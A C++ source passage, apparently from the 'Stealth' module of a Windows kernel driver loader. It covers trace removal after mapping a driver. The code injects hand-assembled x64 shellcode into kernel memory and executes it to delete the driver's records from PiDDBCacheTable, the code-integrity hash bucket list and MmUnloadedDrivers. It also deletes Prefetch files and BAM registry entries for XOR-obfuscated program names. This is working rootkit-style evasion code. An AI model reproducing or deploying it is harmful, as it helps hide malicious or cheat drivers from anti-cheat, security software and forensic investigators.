        (KernelMemory::SetGuardedProtection(kCode, 0x1000, PAGE_EXECUTE_READ) ||
         KernelMemory::MakeExecutable(kCode, 0x1000))) {
        uint32_t deleted = 0;
        if (KernelMemory::CallKernelFunction(&deleted, kCode, kBuf) && deleted) {
            LOG_INFO("Removed driver entry from PiDDBCacheTable");
        }
        if (KernelMemory::SetGuardedProtection(kCode, 0x1000, PAGE_READWRITE)) {
            KernelMemory::WriteToPool(kCode, zeros.data(), zeros.size());
        }
    }

    KernelMemory::WriteToPool(kBuf, zeros.data(), zeros.size());
    KernelMemory::FreeGuardedRegion(kCode, 0x1000);
    KernelMemory::FreeGuardedRegion(kBuf, 0x1000);
}

static void CleanHashBucketList(const std::wstring& driverFileName) {
    if (driverFileName.empty() || driverFileName.size() > 256) return;
    uint64_t listAddr = 0, lockAddr = 0, secListAddr = 0;
    if (!PatternScan::FindKernelHashBucketList(&listAddr, &lockAddr, &secListAddr) || !IsKernelVa(listAddr)) return;

    uint64_t keEnter = KernelMemory::GetKernelExport("KeEnterCriticalRegion");
    uint64_t keLeave = KernelMemory::GetKernelExport("KeLeaveCriticalRegion");
    uint64_t exAcq   = KernelMemory::GetKernelExport("ExAcquireResourceExclusiveLite");
    uint64_t exRel   = KernelMemory::GetKernelExport("ExReleaseResourceLite");
    uint64_t fnExFree = KernelMemory::GetKernelExport("ExFreePoolWithTag");
    if (!fnExFree) fnExFree = KernelMemory::GetKernelExport("ExFreePool");

    struct HashCleanCtx {
        uint64_t heads[2];
        uint64_t lock;
        uint64_t keEnter;
        uint64_t keLeave;
        uint64_t exAcq;
        uint64_t exRel;
        uint64_t targetWstr;
        uint32_t targetChars;
        uint32_t freeCount;
        uint64_t toFree[64];
    };

    static const uint8_t kCleanHashStub[581] = {
        0x40, 0x53, 0x57, 0x41, 0x56, 0x48, 0x83, 0xec, 0x50, 0x48, 0x83, 0x79, 0x10, 0x00, 0x4c, 0x8b,
        0xf1, 0x48, 0x8b, 0x79, 0x20, 0x48, 0x8b, 0x41, 0x30, 0x48, 0x89, 0xbc, 0x24, 0x88, 0x00, 0x00,
        0x00, 0x48, 0x89, 0x84, 0x24, 0x80, 0x00, 0x00, 0x00, 0xc7, 0x44, 0x24, 0x70, 0x00, 0x00, 0x00,
        0x00, 0x74, 0x3f, 0x48, 0x8b, 0x59, 0x28, 0x48, 0x85, 0xdb, 0x74, 0x36, 0x48, 0x85, 0xc0, 0x74,
        0x31, 0x48, 0x8b, 0x41, 0x18, 0x48, 0x85, 0xc0, 0x74, 0x02, 0xff, 0xd0, 0x49, 0x8b, 0x4e, 0x10,
        0xb2, 0x01, 0xff, 0xd3, 0x84, 0xc0, 0x75, 0x12, 0x48, 0x85, 0xff, 0x74, 0x02, 0xff, 0xd7, 0x33,
        0xc0, 0x48, 0x83, 0xc4, 0x50, 0x41, 0x5e, 0x5f, 0x5b, 0xc3, 0xc7, 0x44, 0x24, 0x70, 0x01, 0x00,
        0x00, 0x00, 0x48, 0x89, 0x6c, 0x24, 0x48, 0x33, 0xc0, 0x41, 0x8b, 0x6e, 0x40, 0x48, 0xb9, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x80, 0xff, 0xff, 0x48, 0x89, 0x74, 0x24, 0x40, 0xba, 0x00, 0x04, 0x00,
        0x00, 0x4c, 0x89, 0x64, 0x24, 0x38, 0x4c, 0x89, 0x6c, 0x24, 0x30, 0x4d, 0x8b, 0x6e, 0x38, 0x4c,
        0x89, 0x7c, 0x24, 0x28, 0x48, 0x89, 0x44, 0x24, 0x78, 0x0f, 0x1f, 0x80, 0x00, 0x00, 0x00, 0x00,
        0x49, 0x8b, 0x34, 0xc6, 0x48, 0x3b, 0xf1, 0x0f, 0x82, 0x2f, 0x01, 0x00, 0x00, 0x48, 0x8b, 0x3e,
        0x45, 0x33, 0xff, 0x48, 0x3b, 0xf9, 0x0f, 0x82, 0x1b, 0x01, 0x00, 0x00, 0x4c, 0x8b, 0x27, 0x44,
        0x0f, 0xb7, 0x57, 0x08, 0x4c, 0x8b, 0x5f, 0x10, 0x85, 0xed, 0x0f, 0x84, 0xe2, 0x00, 0x00, 0x00,
        0x41, 0x8b, 0xc2, 0xd1, 0xe8, 0x3b, 0xc5, 0x0f, 0x82, 0xd5, 0x00, 0x00, 0x00, 0x66, 0x44, 0x3b,
        0xd2, 0x0f, 0x87, 0xcb, 0x00, 0x00, 0x00, 0x4c, 0x3b, 0xd9, 0x0f, 0x82, 0xc2, 0x00, 0x00, 0x00,
        0x2b, 0xc5, 0x45, 0x33, 0xc9, 0x49, 0x8d, 0x1c, 0x43, 0x0f, 0x1f, 0x80, 0x00, 0x00, 0x00, 0x00,
        0x42, 0x0f, 0xb7, 0x0c, 0x4b, 0x43, 0x0f, 0xb7, 0x54, 0x4d, 0x00, 0x66, 0x83, 0xf9, 0x41, 0x72,
        0x0f, 0x66, 0x83, 0xf9, 0x5a, 0x44, 0x8d, 0x41, 0x20, 0x66, 0x44, 0x0f, 0x47, 0xc1, 0xeb, 0x04,
        0x44, 0x0f, 0xb7, 0xc1, 0x66, 0x83, 0xfa, 0x41, 0x72, 0x0d, 0x66, 0x83, 0xfa, 0x5a, 0x8d, 0x42,
        0x20, 0x66, 0x0f, 0x47, 0xc2, 0xeb, 0x03, 0x0f, 0xb7, 0xc2, 0x66, 0x44, 0x3b, 0xc0, 0x75, 0x72,
        0x41, 0xff, 0xc1, 0x44, 0x3b, 0xcd, 0x72, 0xb8, 0x41, 0x8d, 0x42, 0xff, 0x4c, 0x89, 0x26, 0x41,
        0xb8, 0xff, 0x03, 0x00, 0x00, 0x66, 0x41, 0x3b, 0xc0, 0x77, 0x26, 0x33, 0xc9, 0x33, 0xc0, 0x66,
        0x41, 0x3b, 0xc2, 0x73, 0x1c, 0x66, 0x66, 0x66, 0x0f, 0x1f, 0x84, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x0f, 0xb7, 0xc1, 0x66, 0xff, 0xc1, 0x42, 0xc6, 0x04, 0x18, 0x00, 0x66, 0x41, 0x3b, 0xca, 0x72,
        0xef, 0x33, 0xc0, 0x0f, 0x1f, 0x40, 0x00, 0x66, 0x0f, 0x1f, 0x84, 0x00, 0x00, 0x00, 0x00, 0x00,
        0xc6, 0x44, 0x38, 0x08, 0x00, 0x48, 0xff, 0xc0, 0x48, 0x83, 0xf8, 0x40, 0x75, 0xf2, 0x41, 0x8b,
        0x46, 0x44, 0x83, 0xf8, 0x40, 0x73, 0x0e, 0x49, 0x89, 0x7c, 0xc6, 0x48, 0x41, 0xff, 0x46, 0x44,
        0xeb, 0x03, 0x48, 0x8b, 0xf7, 0x41, 0xff, 0xc7, 0x49, 0x8b, 0xfc, 0x48, 0xb9, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x80, 0xff, 0xff, 0xba, 0x00, 0x04, 0x00, 0x00, 0x41, 0x81, 0xff, 0x00, 0x08, 0x00,
        0x00, 0x0f, 0x82, 0xdc, 0xfe, 0xff, 0xff, 0x48, 0x8b, 0x44, 0x24, 0x78, 0x48, 0xff, 0xc0, 0x48,
        0x89, 0x44, 0x24, 0x78, 0x48, 0x83, 0xf8, 0x02, 0x0f, 0x85, 0xb2, 0xfe, 0xff, 0xff, 0x83, 0x7c,
        0x24, 0x70, 0x00, 0x4c, 0x8b, 0x7c, 0x24, 0x28, 0x4c, 0x8b, 0x6c, 0x24, 0x30, 0x4c, 0x8b, 0x64,
        0x24, 0x38, 0x48, 0x8b, 0x74, 0x24, 0x40, 0x48, 0x8b, 0x6c, 0x24, 0x48, 0x74, 0x1a, 0x49, 0x8b,
        0x4e, 0x10, 0xff, 0x94, 0x24, 0x80, 0x00, 0x00, 0x00, 0x48, 0x8b, 0x84, 0x24, 0x88, 0x00, 0x00,
        0x00, 0x48, 0x85, 0xc0, 0x74, 0x02, 0xff, 0xd0, 0x41, 0x8b, 0x46, 0x44, 0x48, 0x83, 0xc4, 0x50,
        0x41, 0x5e, 0x5f, 0x5b, 0xc3
    };

    uint64_t kCtx = KernelMemory::AllocateGuardedRegion(0x1000);
    uint64_t kCode = KernelMemory::AllocateGuardedRegion(0x1000);
    if (!kCtx || !kCode) {
        if (kCtx) KernelMemory::FreeGuardedRegion(kCtx, 0x1000);
        if (kCode) KernelMemory::FreeGuardedRegion(kCode, 0x1000);
        return;
    }

    std::vector<uint8_t> zeros(0x1000, 0);
    KernelMemory::WriteToPool(kCtx, zeros.data(), zeros.size());

    const uint64_t kTarget = kCtx + 0x400;
    KernelMemory::WriteToPool(kTarget, driverFileName.c_str(), (driverFileName.size() + 1) * sizeof(wchar_t));

    HashCleanCtx ctx{};
    ctx.heads[0]    = listAddr;
    ctx.heads[1]    = secListAddr;
    ctx.lock        = lockAddr;
    ctx.keEnter     = keEnter;
    ctx.keLeave     = keLeave;
    ctx.exAcq       = exAcq;
    ctx.exRel       = exRel;
    ctx.targetWstr  = kTarget;
    ctx.targetChars = (uint32_t)driverFileName.size();
    KernelMemory::WriteToPool(kCtx, &ctx, sizeof(ctx));

    HashCleanCtx outCtx{};
    uint32_t removed = 0;
    if (KernelMemory::WriteToPool(kCode, kCleanHashStub, sizeof(kCleanHashStub)) &&
        (KernelMemory::SetGuardedProtection(kCode, 0x1000, PAGE_EXECUTE_READ) ||
         KernelMemory::MakeExecutable(kCode, 0x1000))) {
        if (KernelMemory::CallKernelFunction(&removed, kCode, kCtx)) {
            KernelMemory::ReadFromPool(kCtx, &outCtx, sizeof(outCtx));
        }
        if (KernelMemory::SetGuardedProtection(kCode, 0x1000, PAGE_READWRITE)) {
            KernelMemory::WriteToPool(kCode, zeros.data(), zeros.size());
        }
    }

    KernelMemory::WriteToPool(kCtx, zeros.data(), zeros.size());
    KernelMemory::FreeGuardedRegion(kCode, 0x1000);
    KernelMemory::FreeGuardedRegion(kCtx, 0x1000);

    if (fnExFree && removed > 0) {
        uint32_t count = outCtx.freeCount < 64u ? outCtx.freeCount : 64u;
        for (uint32_t i = 0; i < count; ++i) {
            if (IsKernelVa(outCtx.toFree[i])) {
                KernelMemory::CallKernelFunction<void>(nullptr, fnExFree, outCtx.toFree[i], (uint64_t)0);
            }
        }
        LOG_INFO("Removed %u entry(ies) from ci!g_KernelHashBucketList", count);
    }
}

static void CleanMmUnloadedDrivers(const std::wstring& driverFileName) {
    if (driverFileName.empty()) return;
    uint64_t arrPtrAddr = 0, lastPtrAddr = 0;
    if (!PatternScan::FindMmUnloadedDrivers(&arrPtrAddr, &lastPtrAddr) || !IsKernelVa(arrPtrAddr)) return;

    uint64_t arrBase = 0;
    if (!KernelMemory::Read(arrPtrAddr, arrBase) || !IsKernelVa(arrBase)) return;

    struct UNLOADED_DRV {
        uint16_t Length;
        uint16_t MaximumLength;
        uint32_t Pad;
        uint64_t Buffer;
        uint64_t StartAddress;
        uint64_t EndAddress;
        uint64_t CurrentTime;
    };
    static_assert(sizeof(UNLOADED_DRV) == 40, "UNLOADED_DRV size mismatch");

    UNLOADED_DRV entries[50]{};
    if (!KernelMemory::Read(arrBase, entries, sizeof(entries))) return;

    uint32_t lastIdx = 0;
    bool haveLast = IsKernelVa(lastPtrAddr) && KernelMemory::Read(lastPtrAddr, lastIdx) && lastIdx <= 50;

    uint64_t fnExFree = KernelMemory::GetKernelExport("ExFreePoolWithTag");
    if (!fnExFree) fnExFree = KernelMemory::GetKernelExport("ExFreePool");

    bool modified = false;
    bool wrapped = entries[49].StartAddress != 0 || (haveLast && entries[lastIdx < 50 ? lastIdx : 0].StartAddress != 0);
    uint32_t activeCount = (haveLast && !wrapped) ? lastIdx : 50u;
    std::vector<std::pair<uint64_t, uint16_t>> bufsToFree;

    for (uint32_t i = 0; i < activeCount; ) {
        if (entries[i].Length == 0 || entries[i].Length > 512 || !IsKernelVa(entries[i].Buffer)) {
            ++i;
            continue;
        }
        std::vector<wchar_t> wbuf(entries[i].Length / sizeof(wchar_t) + 1, 0);
        if (!KernelMemory::Read(entries[i].Buffer, wbuf.data(), entries[i].Length) ||
            !EndsWithInsensitive(wbuf.data(), driverFileName)) {
            ++i;
            continue;
        }

        bufsToFree.push_back({ entries[i].Buffer, entries[i].Length });

        if (!wrapped && i + 1 <= activeCount) {
            for (uint32_t j = i; j + 1 < activeCount; ++j) {
                entries[j] = entries[j + 1];
            }
            entries[activeCount - 1] = UNLOADED_DRV{};
            --activeCount;
            if (haveLast && lastIdx > 0) --lastIdx;
        } else {
            entries[i] = UNLOADED_DRV{};
            ++i;
        }
        modified = true;
        LOG_INFO("Cleared MmUnloadedDrivers slot %u", i);
    }

    if (modified) {
        KernelMemory::Write(arrBase, entries, sizeof(entries));
        if (haveLast && !wrapped) {
            KernelMemory::Write(lastPtrAddr, lastIdx);
        }
        for (const auto& item : bufsToFree) {
            std::vector<uint8_t> z(item.second, 0);
            KernelMemory::Write(item.first, z.data(), z.size());
            if (fnExFree) {
                KernelMemory::CallKernelFunction<void>(nullptr, fnExFree, item.first, (uint64_t)0);
            }
        }
    }
}

void Stealth::ResolveLoadedDriverRange(void* deviceHandle, const std::wstring& driverFileName, uint64_t* startOut, uint64_t* endOut) {
    if (startOut) *startOut = 0;
    if (endOut) *endOut = 0;
    if (!deviceHandle || deviceHandle == INVALID_HANDLE_VALUE || !Superfetch::IsReady()) return;

    uint64_t fileObj = ResolveKernelFileObject((HANDLE)deviceHandle);
    if (!IsKernelVa(fileObj)) return;

    uint64_t devObj = 0, drvObj = 0, ldrEntry = 0;
    if (!KernelMemory::Read(fileObj + 0x08, devObj) || !IsKernelVa(devObj)) return;
    if (!KernelMemory::Read(devObj + 0x08, drvObj) || !IsKernelVa(drvObj)) return;
    if (!KernelMemory::Read(drvObj + 0x28, ldrEntry) || !IsKernelVa(ldrEntry)) return;

    uint64_t dllBase = 0;
    uint32_t imgSize = 0;
    if (!KernelMemory::Read(ldrEntry + 0x30, dllBase) || !IsKernelVa(dllBase)) return;
    KernelMemory::Read(ldrEntry + 0x40, imgSize);
    if (!imgSize) KernelMemory::Read(drvObj + 0x20, imgSize);

    (void)driverFileName;
    if (startOut) *startOut = dllBase;
    if (endOut) *endOut = imgSize ? (dllBase + imgSize) : (dllBase + 0x20000ULL);
}

void Stealth::CleanLoadedDriverTraces(void* deviceHandle, const std::wstring& driverFileName, uint32_t timeDateStamp) {
    if (!deviceHandle || deviceHandle == INVALID_HANDLE_VALUE) return;
    if (!Superfetch::IsReady()) return;

    CleanPiDDBCache(driverFileName, timeDateStamp);
    CleanHashBucketList(driverFileName);
    CleanMmUnloadedDrivers(driverFileName);
    BlankLoadedDriverName((HANDLE)deviceHandle, driverFileName);
}

static void ScrubPrefetchForExe(const wchar_t* prefix) {
    wchar_t winDir[MAX_PATH]{};
    DWORD n = GetWindowsDirectoryW(winDir, _countof(winDir));
    if (!n || n + 64 >= _countof(winDir)) return;
    std::wstring pat = std::wstring(winDir) + L"\\Prefetch\\" + prefix + L"*.pf";
    WIN32_FIND_DATAW fd{};
    HANDLE h = FindFirstFileW(pat.c_str(), &fd);
    if (h == INVALID_HANDLE_VALUE) return;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
            std::wstring full = std::wstring(winDir) + L"\\Prefetch\\" + fd.cFileName;
            Stealth::DeleteDriverFile(full.c_str());
        }
    } while (FindNextFileW(h, &fd));
    FindClose(h);
}

static void ScrubBamKey(const wchar_t* rootPath, const wchar_t* const* needles, size_t nNeedles) {
    HKEY hBam = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, rootPath, 0, KEY_READ | KEY_WOW64_64KEY, &hBam) != ERROR_SUCCESS)
        return;

    DWORD subIdx = 0;
    wchar_t sidName[256]{};
    DWORD sidLen = _countof(sidName);
    while (RegEnumKeyExW(hBam, subIdx++, sidName, &sidLen, nullptr, nullptr, nullptr, nullptr) == ERROR_SUCCESS) {
        sidLen = _countof(sidName);
        HKEY hSid = nullptr;
        if (RegOpenKeyExW(hBam, sidName, 0, KEY_READ | KEY_SET_VALUE | KEY_WOW64_64KEY, &hSid) != ERROR_SUCCESS)
            continue;

        std::vector<std::wstring> toDelete;
        DWORD valIdx = 0;
        wchar_t valName[1024]{};
        DWORD valLen = _countof(valName);
        while (RegEnumValueW(hSid, valIdx++, valName, &valLen, nullptr, nullptr, nullptr, nullptr) == ERROR_SUCCESS) {
            valLen = _countof(valName);
            std::wstring lower(valName);
            for (auto& ch : lower) ch = towlower(ch);
            for (size_t k = 0; k < nNeedles; ++k) {
                if (needles[k] && *needles[k] && lower.find(needles[k]) != std::wstring::npos) {
                    toDelete.emplace_back(valName);
                    break;
                }
            }
        }
        for (const auto& vn : toDelete) {
            RegDeleteValueW(hSid, vn.c_str());
        }
        RegCloseKey(hSid);
    }
    RegCloseKey(hBam);
}

static std::wstring decode_stealth_name(const uint16_t* enc, size_t n) {
    std::wstring out(n, L'\0');
    for (size_t i = 0; i < n; ++i) {
        out[i] = static_cast<wchar_t>(enc[i] ^ static_cast<uint16_t>(0x5Au + i * 3u));
    }
    return out;
}

static std::wstring to_lower_copy(const std::wstring& s) {
    std::wstring out(s);
    for (auto& ch : out) ch = towlower(ch);
    return out;
}

void Stealth::CleanAllTraces() {

    s_hypervisorActive = false;

    CleanupAllCloakedPages();

    // Scrub service key registry artifacts.
    ScrubRegistry();

    wchar_t selfBaseLower[MAX_PATH]{};
    wchar_t selfPath[MAX_PATH]{};
    if (GetModuleFileNameW(nullptr, selfPath, _countof(selfPath))) {
        const wchar_t* slash = wcsrchr(selfPath, L'\\');
        const wchar_t* base = slash ? (slash + 1) : selfPath;
        if (*base) {
            ScrubPrefetchForExe(base);
            wcsncpy_s(selfBaseLower, _countof(selfBaseLower), base, _TRUNCATE);
            for (size_t i = 0; selfBaseLower[i]; ++i) selfBaseLower[i] = towlower(selfBaseLower[i]);
        }
    }

    static const uint16_t k_dwm[] = { 0x1E,0x0A,0x2D,0x2E,0x27,0x39,0x42,0x2A,0x2A,0x30 };
    static const uint16_t k_ihost[] = { 0x13,0x13,0x34,0x26,0x34,0x27,0x2D,0x23,0x3A,0x3A,0x2B,0x2F,0x50,0xC4,0xDC,0xC2 };
    static const uint16_t k_lnv[] = { 0x36,0x33,0x16,0x0E,0x07,0x19,0x42,0x0A,0x0A,0x10 };

    std::wstring dwmUpper = decode_stealth_name(k_dwm, _countof(k_dwm));
    std::wstring ihostUpper = decode_stealth_name(k_ihost, _countof(k_ihost));
    ScrubPrefetchForExe(dwmUpper.c_str());
    ScrubPrefetchForExe(ihostUpper.c_str());

    std::wstring dwmLower = to_lower_copy(dwmUpper);
    std::wstring ihostLower = to_lower_copy(ihostUpper);
    std::wstring lnvLower = decode_stealth_name(k_lnv, _countof(k_lnv));

    const wchar_t* bamNeedles[] = {
        dwmLower.c_str(),
        ihostLower.c_str(),
        lnvLower.c_str(),
        selfBaseLower[0] ? selfBaseLower : nullptr
    };
    ScrubBamKey(L"SYSTEM\\CurrentControlSet\\Services\\bam\\State\\UserSettings", bamNeedles, _countof(bamNeedles));
    ScrubBamKey(L"SYSTEM\\CurrentControlSet\\Services\\bam\\UserSettings", bamNeedles, _countof(bamNeedles));

    if (!dwmUpper.empty()) SecureZeroMemory(&dwmUpper[0], dwmUpper.size() * sizeof(wchar_t));
    if (!ihostUpper.empty()) SecureZeroMemory(&ihostUpper[0], ihostUpper.size() * sizeof(wchar_t));
    if (!dwmLower.empty()) SecureZeroMemory(&dwmLower[0], dwmLower.size() * sizeof(wchar_t));
    if (!ihostLower.empty()) SecureZeroMemory(&ihostLower[0], ihostLower.size() * sizeof(wchar_t));
    if (!lnvLower.empty()) SecureZeroMemory(&lnvLower[0], lnvLower.size() * sizeof(wchar_t));
    SecureZeroMemory(selfBaseLower, sizeof(selfBaseLower));
    SecureZeroMemory(selfPath, sizeof(selfPath));
}
